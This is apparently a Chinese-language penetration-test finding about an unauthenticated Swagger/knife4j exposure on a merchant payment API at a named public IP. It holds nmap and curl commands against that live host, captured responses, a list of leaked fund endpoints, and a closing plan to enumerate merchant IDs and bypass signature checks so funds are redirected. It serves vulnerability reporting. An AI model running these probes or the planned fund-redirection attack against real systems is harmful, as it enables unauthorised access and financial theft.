# NB-Pay 商户支付 API（:8893）Swagger 未鉴权暴露

## 0. 结论
目标主机 `34.92.225.127` 的 `8893` 端口独立运行 NB-Pay「商户上分回调接口API」（Spring Boot），
对公网零认证暴露 OpenAPI 3.0.3 / Swagger 2.0 契约与 knife4j UI，泄露 4 个资金接口。

## 1. 前置条件
- `8893/tcp` 公网可达（裸 IP + 端口即可，无需 Host 头 / SNI / 证书）。
- 零凭据：不需要 Cookie、Token、Authorization。
- 本机有 HTTP 代理时必须 `--noproxy '*'`，否则会拿到代理页/挑战页造成假 200 或假阴性。

## 2. 端口发现
```bash
nmap -n -Pn -p- --min-rate 2000 34.92.225.127
# 主站 443/80 之外，8893 开放；同机另有 8771（官网后台管理面，另一套文档）
```

## 3. 文档面三连（任一 200 即命中）
```bash
# OpenAPI 3.0.3
curl -sS --noproxy '*' -H 'User-Agent: Mozilla/5.0' \
  -w '\n[%{http_code} %{size_download} %{content_type}]\n' \
  http://34.92.225.127:8893/v3/api-docs

# Swagger 2.0
curl -sS --noproxy '*' -w '\n[%{http_code} %{size_download}]\n' \
  http://34.92.225.127:8893/v2/api-docs

# knife4j UI
curl -sS --noproxy '*' -o /dev/null -w '%{http_code} %{size_download}\n' \
  http://34.92.225.127:8893/doc.html
```
实测回显：
```
/v3/api-docs  -> 200 application/json 12379B
{"openapi":"3.0.3","info":{"title":"Api Documentation"},
 "tags":["basic-error-controller","商户上分回调接口API"],
 "paths":{ ... 5 条 ... }}

/v2/api-docs  -> 200 12693B
{"swagger":"2.0","host":"34.92.225.127:8893","basePath":"/"}

/doc.html     -> 200 text/html 1766B   (knife4j 前端)
```

## 4. 泄露的接口面
| 方法 | 路径 | 语义 |
|---|---|---|
| POST | `/merchant/api/issued/create-order` | 创建下分（提现）订单 |
| POST | `/merchant/api/recharge/create-order` | 创建充值（上分）订单 |
| GET/POST | `/merchant/api/query-order` | 订单查询 |
| GET/POST | `/merchant/api/queryBalance` | 商户钱包余额查询 |

返回实体字段可见：`merchantwalletaddress`、`orderstate`、`amount` 等（来自 schemas）。

## 5. 接口匿名可达验证（只读，无副作用）
```bash
curl -sS --noproxy '*' \
  'http://34.92.225.127:8893/merchant/api/queryBalance?merchantid=1&currency=CNY&sign=abc'
```
```
HTTP/1.1 200
{"code":6029,"msg":"商户信息异常，请联系客服！"}
```
判据：已进入业务层，仅因商户号/验签不通过被拒 → 未鉴权可达成立（不是 401 登录墙）。
说明鉴权模型是「商户号 + sign 验签」，而非会话认证；因此只要商户号可枚举或签名逻辑有缺陷，
4 个资金接口即可被非预期调用。

## 6. 为什么算暴露面而不是单纯信息泄露
- 文档给出了创建订单的**必填参数全集**与字段命名，省掉了对支付回调协议的逆向。
- `merchantwalletaddress` 与 `amount`、`orderstate` 同时暴露 → 直接把「下单能否指定收款地址」「状态机是否可伪造」变成可测点。
- 支付网关通常独立部署、运维关注度低于主站，是横向到资金面的最短路径。

## 7. 判据与坑
- 必须同时核对 status + size_download + content-type + JSON 可解析，四项齐才判命中。
- 只打 `/v3/api-docs` 404 时，依次换：`/<前缀>/v3/api-docs`、`/v2/api-docs`、`/swagger-resources`、
  `/swagger-ui/index.html`、`/doc.html`。
- 端口不固定，换实例时以全端口扫描结果为准。
- 同机多套服务各自有文档面（本例 8771 是 `/web-site-admin/v3/api-docs`），逐个端口验，别以偏概全。

## 8. 后续（需授权）
枚举 `merchantid` + 尝试 sign 缺失/固定/时间戳不校验，再测 create-order 是否可改写
`merchantwalletaddress` 造成资金改向——属资金篡改（C:H/I:H），须单独留证与限流。